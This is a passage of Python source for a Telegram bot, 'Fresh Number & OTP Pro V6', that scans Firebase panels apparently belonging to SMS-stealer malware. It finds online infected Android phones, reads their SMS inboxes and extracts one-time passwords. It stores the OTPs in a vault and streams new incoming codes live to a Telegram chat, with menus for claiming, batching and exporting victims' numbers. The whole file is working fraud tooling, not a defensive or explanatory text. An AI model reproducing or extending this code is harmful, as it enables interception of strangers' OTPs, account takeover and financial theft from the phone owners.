                f"✅ Loaded Fresh V6 DB: {len(STORE['panels'])} panels, "
                f"{len(STORE['custom_filters'])} filters, {len(CLAIMED_POOL)} claimed, "
                f"{len(OTP_VAULT)} OTPs, {len(USED_NUMBERS)} used."
            )
        except Exception as e:
            logger.error(f"Error loading DB: {e}")
        finally:
            if not conn.closed:
                conn.close()

    if not loaded_from_db and os.path.exists(STORE_FILE):
        try:
            with open(STORE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            with DATA_LOCK:
                for k, v in data.items():
                    if k in STORE:
                        STORE[k] = v
                for c in data.get("claimed_pool", []):
                    if isinstance(c, dict) and c.get("phone"):
                        CLAIMED_POOL.append(c)
            if STORE.get("last_chat_id") and not CURRENT_CHAT_ID:
                CURRENT_CHAT_ID = STORE.get("last_chat_id")
        except Exception:
            pass

    _import_legacy_local_files()


def save_store():
    with STORE_SAVE_LOCK:
        with DATA_LOCK:
            data = dict(STORE)
            data["panels"] = list(STORE.get("panels", []))
            data["custom_filters"] = [dict(r) for r in STORE.get("custom_filters", [])]
            claimed_snap = list(CLAIMED_POOL[:30])

        conn = get_db_connection()
        if conn:
            try:
                with conn.cursor() as cur:
                    cur.execute("""
                        INSERT INTO fresh_bot_store (id, data, updated_at)
                        VALUES ('fresh_main_store', %s, CURRENT_TIMESTAMP)
                        ON CONFLICT (id) DO UPDATE SET data = EXCLUDED.data, updated_at = CURRENT_TIMESTAMP;
                    """, [json.dumps(data)])
                conn.commit()
            except Exception as e:
                logger.error(f"Error saving store to Postgres: {e}")
            finally:
                conn.close()

        try:
            local_dump = dict(data)
            local_dump["claimed_pool"] = claimed_snap
            with open(STORE_FILE, "w", encoding="utf-8") as f:
                json.dump(local_dump, f, indent=2)
        except Exception:
            pass


def persist_used_number(phone: str):
    if not phone:
        return
    with DATA_LOCK:
        already = phone in USED_NUMBERS
        USED_NUMBERS.add(phone)
    if already:
        return
    try:
        with open(USED_NUMBERS_FILE, "a", encoding="utf-8") as f:
            f.write(f"{phone}\n")
    except Exception:
        pass
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("INSERT INTO fresh_used_numbers (phone) VALUES (%s) ON CONFLICT (phone) DO NOTHING;", [phone])
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def persist_claimed_entry(entry: Dict[str, Any]):
    phone = entry.get("phone", "")
    if not phone:
        return
    with DATA_LOCK:
        global CLAIMED_POOL
        CLAIMED_POOL = [c for c in CLAIMED_POOL if c.get("phone") != phone]
        CLAIMED_POOL.insert(0, entry)
        if len(CLAIMED_POOL) > 30:
            CLAIMED_POOL = CLAIMED_POOL[:30]

    v = entry.get("vitality", {})
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("""
                    INSERT INTO fresh_claimed_pool (phone, cid, panel, badge, battery, model, claimed_at, updated_at)
                    VALUES (%s, %s, %s, %s, %s, %s, %s, CURRENT_TIMESTAMP)
                    ON CONFLICT (phone) DO UPDATE SET
                        cid = EXCLUDED.cid, panel = EXCLUDED.panel, badge = EXCLUDED.badge,
                        battery = EXCLUDED.battery, model = EXCLUDED.model,
                        claimed_at = EXCLUDED.claimed_at, updated_at = CURRENT_TIMESTAMP;
                """, [
                    phone, str(entry.get("cid", "")), str(entry.get("panel", "")),
                    str(v.get("badge", "🟢 Online")), str(v.get("battery", "N/A")),
                    str(v.get("model", "Android")), float(entry.get("claimed_at", time.time())),
                ])
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()
    save_store()


def persist_otp_vault_hit(phone: str, sender: str, otp: str, body: str, ts_ist: str):
    item = {"phone": phone, "sender": sender, "otp": otp or "", "body": body[:200], "ts_ist": ts_ist}
    with DATA_LOCK:
        OTP_VAULT.insert(0, item)
        if len(OTP_VAULT) > 40:
            OTP_VAULT[:] = OTP_VAULT[:40]
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute(
                    "INSERT INTO fresh_otp_vault (phone, sender, otp, body, ts_ist) VALUES (%s, %s, %s, %s, %s);",
                    [phone, sender, otp or "", body[:300], ts_ist]
                )
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def clear_used_numbers_db():
    with DATA_LOCK:
        USED_NUMBERS.clear()
    try:
        with open(USED_NUMBERS_FILE, "w", encoding="utf-8") as f:
            f.write("")
    except Exception:
        pass
    conn = get_db_connection()
    if conn:
        try:
            with conn.cursor() as cur:
                cur.execute("TRUNCATE TABLE fresh_used_numbers;")
            conn.commit()
        except Exception:
            pass
        finally:
            conn.close()


def register_target(target: Dict[str, Any]) -> str:
    global TARGET_SEQ
    with DATA_LOCK:
        TARGET_SEQ += 1
        tid = f"r{TARGET_SEQ}"
        light = {k: v for k, v in target.items() if k != "parsed_msgs"}
        TARGET_REGISTRY[tid] = light
        if len(TARGET_REGISTRY) > 2500:
            for k in list(TARGET_REGISTRY.keys())[:800]:
                TARGET_REGISTRY.pop(k, None)
    return tid


# ─── ASYNC ONLINE-FIRST FIREBASE ENGINE ──────────────────────────────────────
class FreshEngine:
    def __init__(self):
        self.session: Optional[aiohttp.ClientSession] = None

    async def get_session(self) -> aiohttp.ClientSession:
        if self.session is None or self.session.closed:
            connector = aiohttp.TCPConnector(
                limit=180,
                limit_per_host=25,
                ttl_dns_cache=300,
                enable_cleanup_closed=True,
                ssl=False
            )
            self.session = aiohttp.ClientSession(connector=connector, timeout=aiohttp.ClientTimeout(total=8.0))
        return self.session

    async def _fb_get_json(self, url: str, timeout_sec: float = 6.5) -> Tuple[int, Any]:
        s = await self.get_session()
        try:
            async with s.get(url, timeout=timeout_sec) as r:
                if r.status == 200:
                    return 200, await r.json(content_type=None)
                return r.status, None
        except Exception:
            return 0, None

    async def _detect_sms_subpath_and_messages(
        self, base: str, key: str, cid: str, hint: Optional[str] = None
    ) -> Tuple[str, Any]:
        subpaths = [hint] + [sp for sp in ("messages", "sms", "inbox") if sp != hint] if hint else ["messages", "sms", "inbox"]
        for sp in subpaths[:3]:
            st, data = await self._fb_get_json(_fb_url(base, f"{sp}/{cid}.json", key), 7.0)
            if st == 200 and isinstance(data, (dict, list)) and data:
                PANEL_SUBPATH_CACHE[base] = sp
                return sp, data
            if st == 0:
                break
        return hint or "messages", None

    async def _fetch_client_record(self, base: str, key: str, cid: str, root_hint: Optional[str] = None) -> Optional[dict]:
        roots = [root_hint] + [rk for rk in ROOT_KEYS[:3] if rk != root_hint] if root_hint else ROOT_KEYS[:3]
        for rk in roots:
            st, cdata = await self._fb_get_json(_fb_url(base, f"{rk}/{cid}.json", key), 2.5)
            if st == 200 and isinstance(cdata, dict) and cdata:
                return cdata
        return None

    def _build_vitality(self, parsed_msgs: List[Tuple[float, str, str, str, dict]], cdata: Optional[dict]) -> Dict[str, Any]:
        last_ts = parsed_msgs[0][0] if parsed_msgs else 0.0
        msg_count = len(parsed_msgs)
        battery = "N/A"
        model = "Android"
        carrier = extract_carrier_from_client(cdata) if cdata else "N/A"
        client_online = False

        if isinstance(cdata, dict):
            b_lvl = cdata.get("battery") or cdata.get("batteryLevel") or cdata.get("batteryPercentage")
            if b_lvl is not None:
                battery = str(b_lvl) if "%" in str(b_lvl) else f"{b_lvl}%"
            m_name = cdata.get("model") or cdata.get("deviceModel") or cdata.get("manufacturer") or cdata.get("deviceName")
            if m_name:
                model = str(m_name).strip()[:32]
            client_online = _is_online(cdata)

        if last_ts > 0:
            rel_str, _ = format_msg_time(last_ts)
            diff_sec = max(0.0, (time.time() * 1000.0 - last_ts) / 1000.0)
            if client_online:
                badge = f"🟢 Online ({rel_str})"
            elif diff_sec <= 600:
                badge = f"🟡 Recent ({rel_str})"
            else:
                badge = f"🔴 Offline ({rel_str})"
        else:
            badge = "🟢 Online (Clean)" if client_online else "🔴 Offline"

        return {
            "online": client_online,
            "badge": badge,
            "last_ts": last_ts,
            "battery": battery,
            "model": model,
            "carrier": carrier,
            "msg_count": msg_count,
        }

    async def check_device_vitality(self, panel_entry: str, cid: str, sp_hint: Optional[str] = None) -> Dict[str, Any]:
        base, key = _parse_panel_entry(panel_entry)
        (_, msgs_raw), cdata = await asyncio.gather(
            self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint or PANEL_SUBPATH_CACHE.get(base)),
            self._fetch_client_record(base, key, cid)
        )
        parsed = parse_messages_list(msgs_raw, include_future=False) if msgs_raw else []
        return self._build_vitality(parsed, cdata)

    async def fetch_latest_5_messages(self, panel_entry: str, cid: str, phone: str, sp_hint: Optional[str] = None) -> str:
        base, key = _parse_panel_entry(panel_entry)
        sp, msgs_raw = await self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint or PANEL_SUBPATH_CACHE.get(base))
        if not msgs_raw:
            return f"📭 Inbox is empty on device <code>{html.escape(cid)}</code>."

        parsed = parse_messages_list(msgs_raw, include_future=False)
        if not parsed:
            return f"📭 Koi valid current/past SMS nahi mila on <code>{html.escape(cid)}</code>."

        top5 = parsed[:5]
        latest_ts = top5[0][0]
        rel_time, exact_time = format_msg_time(latest_ts)

        out = [
            f"📩 <b>LATEST SMS FOR</b> <code>{html.escape(phone)}</code>",
            "━━━━━━━━━━━━━━━━━━━━━━",
            f"🕒 <b>LATEST VALID SMS:</b> <code>{exact_time} ({rel_time})</code>",
            f"📂 <b>Subpath:</b> <code>/{html.escape(sp)}</code>",
            "━━━━━━━━━━━━━━━━━━━━━━\n",
        ]
        for i, (ts_val, _, sender, body, _) in enumerate(top5, 1):
            dtime = datetime.fromtimestamp(ts_val / 1000.0, tz=IST).strftime("%d-%b %I:%M:%S %p") if ts_val > 0 else "N/A"
            otp = extract_otp(body)
            otp_line = f"\n🔑 <b>OTP:</b> <code>{html.escape(otp)}</code>" if otp else ""
            out.append(
                f"<b>{i}. [{html.escape(sender)}]</b> <i>({html.escape(dtime)} IST)</i>\n"
                f"💬 {html.escape(body)}{otp_line}\n"
            )
        out.append("━━━━━━━━━━━━━━━━━━━━━━")
        return "\n".join(out)

    async def scan_and_rank_all_devices(self, notify_chat: Optional[int] = None) -> List[Dict[str, Any]]:
        global IS_SCANNING, LAST_SCAN_TIME, LAST_SCAN_DURATION, ALL_ONLINE_CACHE
        if IS_SCANNING:
            return RANKED_DEVICES

        IS_SCANNING = True
        t0 = time.time()
        add_to_queue("🔍 Fast Online Scan sweep start...")
        try:
            with DATA_LOCK:
                panels = list(STORE.get("panels", []))
            eff_conc = min(180, max(60, int(STORE.get("concurrency", 120))))
            sem = asyncio.Semaphore(eff_conc)

            # Preload cid -> phone fallback map from devs.json (strictly used only for confirmed ONLINE devices)
            cid_phone_hints: Dict[str, str] = {}
            if os.path.exists(DEVS_FILE):
                try:
                    with open(DEVS_FILE, "r", encoding="utf-8", errors="ignore") as f:
                        dcache = json.load(f)
                    if isinstance(dcache, list):
                        for d in dcache:
                            if isinstance(d, dict) and d.get("cid") and d.get("phone"):
                                ph = clean_phone(d.get("phone"))
                                if ph:
                                    cid_phone_hints[str(d["cid"])] = ph
                except Exception:
                    pass

            SCAN_PROGRESS.update({"phase": "Stage 1/2: Panels Discovery", "done": 0, "total": len(panels)})

            alive_panels = 0
            locked_panels = 0
            error_panels = 0
            online_candidates: List[Dict[str, Any]] = []

            async def stage1_panel(panel_entry: str):
                nonlocal alive_panels, locked_panels, error_panels
                base, key = _parse_panel_entry(panel_entry)
                if base in LOCKED_PANELS:
                    locked_panels += 1
                    SCAN_PROGRESS["done"] += 1
                    return
                async with sem:
                    cached_rk = PANEL_ROOT_CACHE.get(base)
                    roots_order = [cached_rk] + [r for r in ("clients", "devices", "users") if r != cached_rk] if cached_rk else ("clients", "devices", "users")
                    found_any = False
                    for rk in roots_order:
                        st, data = await self._fb_get_json(_fb_url(base, f"{rk}.json", key), 7.5)
                        if st == 423 or st == 401:
                            LOCKED_PANELS.add(base)
                            locked_panels += 1
                            SCAN_PROGRESS["done"] += 1
                            return
                        if st == 0:
                            break  # Avoid chaining extra timeouts on unreachable hosts
                        if st == 200 and isinstance(data, dict) and data:
                            PANEL_ROOT_CACHE[base] = rk
                            alive_panels += 1
                            found_any = True
                            for cid, dev in data.items():
                                if isinstance(dev, dict) and _is_online(dev):
                                    online_candidates.append({
                                        "panel": base,
                                        "panel_entry": panel_entry,
                                        "cid": str(cid),
                                        "root_key": rk,
                                        "cdata": dev,
                                    })
                            break
                    if not found_any:
                        error_panels += 1
                    SCAN_PROGRESS["done"] += 1

            await asyncio.gather(*[stage1_panel(p) for p in panels], return_exceptions=True)

            STATS["alive_panels"] = alive_panels
            STATS["locked_panels"] = locked_panels
            STATS["error_panels"] = error_panels
            STATS["total_online_raw"] = len(online_candidates)
            add_to_queue(f"📡 Stage 1: {alive_panels} alive, {len(online_candidates)} online devices")

            SCAN_PROGRESS.update({"phase": "Stage 2/2: Fetching Online SMS", "done": 0, "total": len(online_candidates)})
            enriched_online: List[Dict[str, Any]] = []
            msg_sem = asyncio.Semaphore(eff_conc)

            async def stage2_device(cand: Dict[str, Any]):
                base = cand["panel"]
                _, key = _parse_panel_entry(cand["panel_entry"])
                cid = cand["cid"]
                cdata = cand["cdata"]
                async with msg_sem:
                    try:
                        sp, msgs_raw = await self._detect_sms_subpath_and_messages(base, key, cid, hint=PANEL_SUBPATH_CACHE.get(base))
                        if not msgs_raw and isinstance(cdata, dict):
                            for emb in ("messages", "sms", "inbox"):
                                if isinstance(cdata.get(emb), (dict, list)) and cdata.get(emb):
                                    msgs_raw = cdata.get(emb)
                                    sp = f"{cand['root_key']}/{cid}/{emb}"
                                    break

                        parsed_msgs = parse_messages_list(msgs_raw, include_future=False) if msgs_raw else []
                        phone = extract_phone_from_client_dict(cdata)
                        if not phone and msgs_raw:
                            phone = extract_phone_from_messages(msgs_raw)
                        if not phone:
                            phone = cid_phone_hints.get(cid)
                        if not phone or len(phone) != 10 or phone[0] not in "6789":
                            return

                        vitality = self._build_vitality(parsed_msgs, cdata)
                        if not vitality["online"]:
                            return

                        last_ts = parsed_msgs[0][0] if parsed_msgs else 0.0
                        enriched_online.append({
                            "panel": base,
                            "panel_entry": cand["panel_entry"],
                            "cid": cid,
                            "phone": phone,
                            "sms_subpath": sp,
                            "root_key": cand["root_key"],
                            "last_msg_ts": last_ts,
                            "sms_count": len(parsed_msgs),
                            "vitality": vitality,
                            "parsed_msgs": parsed_msgs,
                        })
                    finally:
                        SCAN_PROGRESS["done"] += 1

            await asyncio.gather(*[stage2_device(c) for c in online_candidates], return_exceptions=True)

            by_phone: Dict[str, Dict[str, Any]] = {}
            for item in enriched_online:
                ph = item["phone"]
                prev = by_phone.get(ph)
                if prev is None or item["last_msg_ts"] > prev["last_msg_ts"]:
                    by_phone[ph] = item

            deduped = list(by_phone.values())
            deduped.sort(key=lambda x: x.get("last_msg_ts", 0.0), reverse=True)

            with DATA_LOCK:
                ALL_ONLINE_CACHE = deduped
            rebuild_filtered_pools_from_cache()

            LAST_SCAN_TIME = time.time()
            LAST_SCAN_DURATION = round(LAST_SCAN_TIME - t0, 2)
            STATS["scans_completed"] += 1
            SCAN_PROGRESS.update({"phase": "Done", "done": len(online_candidates), "total": len(online_candidates)})
            add_to_queue(
                f"✅ Sweep {LAST_SCAN_DURATION}s | Online={STATS['total_online_raw']} | "
                f"LiveReady={STATS['total_live_numbers']} | Blocked={STATS['filtered_out']}"
            )
            return RANKED_DEVICES
        finally:
            IS_SCANNING = False

    async def background_prewarmer(self):
        await asyncio.sleep(1.0)
        while True:
            try:
                if STORE.get("auto_prewarm", True):
                    with DATA_LOCK:
                        panels_cnt = len(STORE.get("panels", []))
                        cache_empty = len(ALL_ONLINE_CACHE) == 0
                    stale = (LAST_SCAN_TIME == 0.0) or ((time.time() - LAST_SCAN_TIME) > 180.0)
                    if panels_cnt > 0 and (cache_empty or stale) and not IS_SCANNING:
                        await self.scan_and_rank_all_devices()
                await asyncio.sleep(8.0)
            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.debug(f"Prewarmer notice: {e}")
                await asyncio.sleep(8.0)

    async def stream_device_otps(self, target: Dict[str, Any], tid: str, chat_id: int):
        phone = target["phone"]
        cid = target["cid"]
        panel_entry = target.get("panel_entry") or target["panel"]
        base, key = _parse_panel_entry(panel_entry)
        sp_hint = target.get("sms_subpath") or PANEL_SUBPATH_CACHE.get(base) or "messages"

        persist_used_number(phone)
        rebuild_filtered_pools_from_cache()
        seen_mids: Set[str] = set()

        sp, init_data = await self._detect_sms_subpath_and_messages(base, key, cid, hint=sp_hint)
        if isinstance(init_data, dict):
            seen_mids.update(str(k) for k in init_data.keys())
        elif isinstance(init_data, list):
            seen_mids.update(str(i) for i in range(len(init_data)))

        timeout_min = int(STORE.get("stream_timeout_min", 15) or 0)
        start_ts = time.time()
        add_to_queue(f"📡 Stream ON: {phone} (/{sp})")

        try:
            while True:
                if timeout_min > 0 and (time.time() - start_ts) >= (timeout_min * 60):
                    add_to_queue(f"⏱ Auto-expired stream: {phone} ({timeout_min}m)")
                    break

                await asyncio.sleep(1.0)
                st, data = await self._fb_get_json(_fb_url(base, f"{sp}/{cid}.json", key), 3.0)
                if st != 200 or not data:
                    continue

                items = data.items() if isinstance(data, dict) else [(str(idx), v) for idx, v in enumerate(data) if v is not None]
                now_ms = time.time() * 1000.0
                for mid, mdata in items:
                    mid_s = str(mid)
                    if mid_s in seen_mids:
                        continue
                    seen_mids.add(mid_s)
                    if mid_s.lower().startswith("zzzz") or not isinstance(mdata, dict):
                        continue

                    ts_ms = get_msg_timestamp_ms(mdata, mid_s, now_ms=now_ms)
                    if ts_ms <= 0:
                        continue

                    txt = str(mdata.get("message") or mdata.get("body") or mdata.get("text") or mdata.get("content") or "").strip()
                    sender = str(mdata.get("sender") or mdata.get("from") or mdata.get("address") or "UNKNOWN").strip()
                    if not txt:
                        continue

                    otp = extract_otp(txt)
                    now_ist = datetime.now(IST).strftime("%I:%M:%S %p IST")
                    STATS["live_sms"] += 1
                    if otp:
                        STATS["live_otps"] += 1
                    if tid in ACTIVE_STREAMS:
                        ACTIVE_STREAMS[tid]["hits"] += 1

                    persist_otp_vault_hit(phone, sender, otp or "", txt, now_ist)
                    add_to_queue(f"🔥 LIVE SMS {phone} [{sender}]: {otp or txt[:32]}")

                    alert_text = (
                        f"🔥 <b>INCOMING LIVE OTP / SMS!</b>\n"
                        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                        f"📱 <b>Phone:</b> <code>{html.escape(phone)}</code>\n"
                        f"🏢 <b>Sender:</b> <code>{html.escape(sender)}</code>\n"
                        f"🕒 <b>Time:</b> <code>{now_ist}</code>\n"
                    )
                    if otp:
                        alert_text += f"\n🔑 <b>LIVE OTP:</b> <code>{html.escape(otp)}</code>\n"
                    alert_text += f"\n💬 <blockquote>{html.escape(txt)}</blockquote>"

                    kb = types.InlineKeyboardMarkup(row_width=2)
                    kb.add(
                        ib("📩 Latest 5 Msg", f"fetch:{tid}", "primary"),
                        ib("⏹ Stop Stream", f"stop_one:{tid}", "danger")
                    )
                    safe_send_message(chat_id, alert_text, parse_mode="HTML", reply_markup=kb)
        except asyncio.CancelledError:
            add_to_queue(f"⏹ Stream stopped: {phone}")
            raise
        finally:
            ACTIVE_STREAMS.pop(tid, None)

    async def lookup_phone_across_cache(self, phone: str) -> Optional[Dict[str, Any]]:
        with DATA_LOCK:
            for pool in (CLAIMED_POOL, ALL_ONLINE_CACHE, RANKED_DEVICES):
                for item in pool:
                    if item.get("phone") == phone:
                        return dict(item)
        return None

    async def _fb_write_json(self, method: str, url: str, payload: dict, timeout_sec: float = 6.0) -> int:
        s = await self.get_session()
        try:
            async with s.request(method, url, json=payload, timeout=timeout_sec) as r:
                return r.status
        except Exception:
            return 0


def _run_async(coro, timeout=45):
    if ENGINE_LOOP is None:
        raise RuntimeError("Async engine loop not running")
    fut = asyncio.run_coroutine_threadsafe(coro, ENGINE_LOOP)
    return fut.result(timeout=timeout)


def _fire_async(coro):
    if ENGINE_LOOP is None:
        return None
    return asyncio.run_coroutine_threadsafe(coro, ENGINE_LOOP)


def start_engine_loop():
    global ENGINE_LOOP, ENGINE_THREAD, ENGINE_INSTANCE
    if ENGINE_THREAD and ENGINE_THREAD.is_alive():
        return
    ready = threading.Event()

    def _runner():
        global ENGINE_LOOP, ENGINE_INSTANCE
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        ENGINE_LOOP = loop
        ENGINE_INSTANCE = FreshEngine()
        loop.create_task(ENGINE_INSTANCE.background_prewarmer())
        ready.set()
        loop.run_forever()

    ENGINE_THREAD = threading.Thread(target=_runner, daemon=True)
    ENGINE_THREAD.start()
    ready.wait(timeout=5)


def start_stream_for_target(target: Dict[str, Any], chat_id: int) -> str:
    tid = register_target(target)
    if not ENGINE_INSTANCE or not ENGINE_LOOP:
        return tid
    if not STORE.get("multi_stream", True) and ACTIVE_STREAMS:
        for sinfo in list(ACTIVE_STREAMS.values()):
            t = sinfo.get("task")
            if t and not t.done():
                ENGINE_LOOP.call_soon_threadsafe(t.cancel)
        ACTIVE_STREAMS.clear()
    if any(s["target"].get("phone") == target.get("phone") for s in ACTIVE_STREAMS.values()):
        return tid
    fut = asyncio.run_coroutine_threadsafe(ENGINE_INSTANCE.stream_device_otps(target, tid, chat_id), ENGINE_LOOP)
    ACTIVE_STREAMS[tid] = {"task": fut, "target": target, "started_at": time.time(), "hits": 0}
    return tid


# ─── REPLY KEYBOARD & UI BUILDERS ────────────────────────────────────────────
def get_reply_keyboard() -> types.ReplyKeyboardMarkup:
    markup = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    markup.add(
        types.KeyboardButton("⚡ Extract Fresh Number"),
        types.KeyboardButton("📦 Extract 5 Batch")
    )
    markup.add(
        types.KeyboardButton("📊 Live Rank Browser"),
        types.KeyboardButton("🔍 Global SMS Search")
    )
    markup.add(
        types.KeyboardButton("📋 My Claimed & OTPs"),
        types.KeyboardButton("🎯 Filter Rules")
    )
    markup.add(
        types.KeyboardButton("🏷 Service Radar"),
        types.KeyboardButton("📡 Live Radar")
    )
    markup.add(
        types.KeyboardButton("🔄 Re-Scan Online"),
        types.KeyboardButton("📂 Panels & Settings")
    )
    markup.add(
        types.KeyboardButton("⏹ Stop Streams")
    )
    return markup


def get_main_menu_text() -> str:
    with DATA_LOCK:
        panels_cnt = len(STORE.get("panels", []))
        prewarm_cnt = len(PREWARMED_QUEUE)
        claimed_cnt = len(CLAIMED_POOL)
        vault_cnt = len(OTP_VAULT)
        used_cnt = len(USED_NUMBERS)
        bb_on = STORE.get("bigbon_filter", False)
        custom_active = sum(1 for r in STORE.get("custom_filters", []) if r.get("enabled", True))
        custom_total = len(STORE.get("custom_filters", []))

    streams_cnt = len(ACTIVE_STREAMS)
    stream_lbl = f"🔥 {streams_cnt} Streaming" if streams_cnt else "⚪ Idle"
    scan_lbl = "🔄 Scanning..." if IS_SCANNING else ("🟢 Online Engine Ready" if LAST_SCAN_TIME > 0 else "🟡 Initializing...")
    last_ago = f"{int(time.time() - LAST_SCAN_TIME)}s ago" if LAST_SCAN_TIME > 0 else "Starting"

    return (
        "📱 <b>FRESH NUMBER &amp; OTP PRO V6</b> ⚡\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🟢 <b>TOTAL LIVE NUMBERS:</b> <b>{STATS['total_live_numbers']}</b> <i>(Online &amp; Filtered)</i>\n"
        f"📡 <b>Raw Online Devices:</b> <code>{STATS['total_online_raw']}</code> | ⚡ <b>Buffer:</b> <code>{prewarm_cnt}</code>\n"
        f"⚙️ <b>Status:</b> {scan_lbl} <i>({last_ago}, {LAST_SCAN_DURATION}s)</i>\n"
        f"📂 <b>Panels:</b> <code>{panels_cnt}</code> (🟢 {STATS['alive_panels']} Alive | 🔒 {STATS['locked_panels']} Locked)\n"
        f"🎯 <b>Filters ({custom_active}/{custom_total} Rules | Bigbon {'ON' if bb_on else 'OFF'}):</b>\n"
        f"   <i>{get_active_filters_summary()}</i>\n"
        f"🔥 <b>Streams:</b> {stream_lbl} | 🔑 <b>OTP Vault:</b> <code>{vault_cnt}</code>\n"
        f"📋 <b>Claimed:</b> <code>{claimed_cnt}</code> | 🚫 <b>Used:</b> <code>{used_cnt}</code> | 🧹 <b>Blocked:</b> <code>{STATS['filtered_out']}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "💡 <i>Paste any 10-digit number for instant lookup, or upload <code>.txt</code> panels anytime!</i>"
    )


def get_main_menu_keyboard() -> types.InlineKeyboardMarkup:
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib(f"⚡ Extract ({STATS['total_live_numbers']} Live)", "extract_fresh", "success"),
        ib("📦 Batch 5 Numbers", "extract_batch_5", "success")
    )
    kb.add(
        ib("🔄 Refresh Dashboard", "main_menu", "primary"),
        ib("📥 Export Live (.txt)", "export_live_txt", "primary")
    )
    return kb


def send_dashboard(chat_id: int, message_id: Optional[int] = None, attach_reply_kb: bool = False):
    global DASHBOARD_MSG_ID
    if attach_reply_kb:
        res = safe_send_message(chat_id, get_main_menu_text(), parse_mode="HTML", reply_markup=get_reply_keyboard())
        if res:
            DASHBOARD_MSG_ID = res.message_id
        return res
    res = safe_edit_or_send(chat_id, message_id, get_main_menu_text(), reply_markup=get_main_menu_keyboard())
    if res:
        DASHBOARD_MSG_ID = res.message_id
    return res


def generate_live_radar_text() -> str:
    with DATA_LOCK:
        panels_cnt = len(STORE.get("panels", []))
        prewarm_cnt = len(PREWARMED_QUEUE)
        used_cnt = len(USED_NUMBERS)

    with LIVE_LOCK:
        logs = list(LIVE_QUEUE[-8:])
    log_text = "\n".join(html.escape(l) for l in logs) if logs else "⚡ Engine active..."

    stream_lines = []
    for tid, sinfo in list(ACTIVE_STREAMS.items())[:6]:
        t = sinfo["target"]
        age = int(time.time() - sinfo["started_at"])
        stream_lines.append(f"• <code>{html.escape(t['phone'])}</code> ({sinfo['hits']} hits, {age}s)")
    stream_block = "\n".join(stream_lines) if stream_lines else "<i>No active OTP stream</i>"

    return (
        "┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓\n"
        "   📡 <b>FRESH OTP LIVE RADAR V6</b> ⚡\n"
        "┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛\n"
        f"• 🟢 <b>Total Live Numbers:</b> <b>{STATS['total_live_numbers']}</b> (Raw Online: <code>{STATS['total_online_raw']}</code>)\n"
        f"• ⚡ <b>Instant Ready:</b> <code>{prewarm_cnt}</code> | 🧹 <b>Filtered Out:</b> <code>{STATS['filtered_out']}</code>\n"
        f"• 📂 <b>Panels:</b> <code>{panels_cnt}</code> (🟢 {STATS['alive_panels']} | 🔒 {STATS['locked_panels']}) | ⏱ <code>{LAST_SCAN_DURATION}s</code>\n"
        f"• 📱 <b>Dispensed:</b> <code>{STATS['dispensed']}</code> | 🔑 <b>OTPs:</b> <b>{STATS['live_otps']}</b> | 🚫 <b>Used:</b> <code>{used_cnt}</code>\n"
        f"• 🎯 <b>Filters:</b> <i>{get_active_filters_summary()}</i>\n\n"
        f"📡 <b>ACTIVE STREAMS ({len(ACTIVE_STREAMS)}):</b>\n{stream_block}\n\n"
        f"📋 <b>ENGINE LOGS:</b>\n<blockquote>{log_text}</blockquote>"
    )


def send_live_radar_message(chat_id: int, message_id: Optional[int] = None):
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(ib("🔄 Refresh Radar", "live_radar", "primary"), ib("⏹ Stop All Streams", "stop_all_streams", "danger"))
    kb.add(ib("🏠 Dashboard", "main_menu", "primary"))
    safe_edit_or_send(chat_id, message_id, generate_live_radar_text(), reply_markup=kb)


def send_filter_menu_message(chat_id: int, message_id: Optional[int] = None):
    with DATA_LOCK:
        bb_on = STORE.get("bigbon_filter", False)
        rules = [dict(r) for r in STORE.get("custom_filters", [])]

    lines = [
        "🎯 <b>SENDER &amp; MESSAGE FILTER ENGINE</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"🟢 <b>Live Passing Numbers:</b> <b>{STATS['total_live_numbers']}</b> / <code>{STATS['total_online_raw']}</code>",
        f"🎯 <b>Bigbon 7D Exclude:</b> {'🟢 ON' if bb_on else '⚪ OFF'} | 🧹 <b>Blocked:</b> <code>{STATS['filtered_out']}</code>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n",
    ]
    if rules:
        for i, r in enumerate(rules, 1):
            st_icon = "🟢" if r.get("enabled", True) else "⚪"
            mode_badge = "🚫 EXCLUDE" if r.get("mode", "exclude") == "exclude" else "✅ ONLY MATCH"
            s_val = html.escape(str(r.get("sender") or "*"))
            m_val = html.escape(str(r.get("msg") or "*"))
            lines.append(
                f"<b>{i}. {st_icon} {html.escape(r.get('name', 'Rule'))}</b> [{mode_badge}]\n"
                f"   🏢 Sender: <code>{s_val}</code> | 💬 Msg: <code>{m_val}</code>"
            )
    else:
        lines.append("<i>No custom rules yet. Tap <b>➕ Add Sender+Msg Filter</b>!</i>")

    lines.append("\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.add(
        ib("➕ Add Sender+Msg Filter", "add_filter_wizard", "success"),
        ib("🟢 Bigbon: ON" if bb_on else "⚪ Bigbon: OFF", "toggle_bigbon", "success" if bb_on else "primary")
    )
    for idx, r in enumerate(rules[:8]):
        rid = r["id"]
        st_icon = "🟢" if r.get("enabled", True) else "⚪"
        short_name = (r.get("name") or f"Rule {idx+1}")[:18]
        kb.add(
            ib(f"{st_icon} {short_name}", f"toggle_rule:{rid}", "primary"),
            ib(f"🗑 Delete #{idx+1}", f"del_rule:{rid}", "danger")
        )
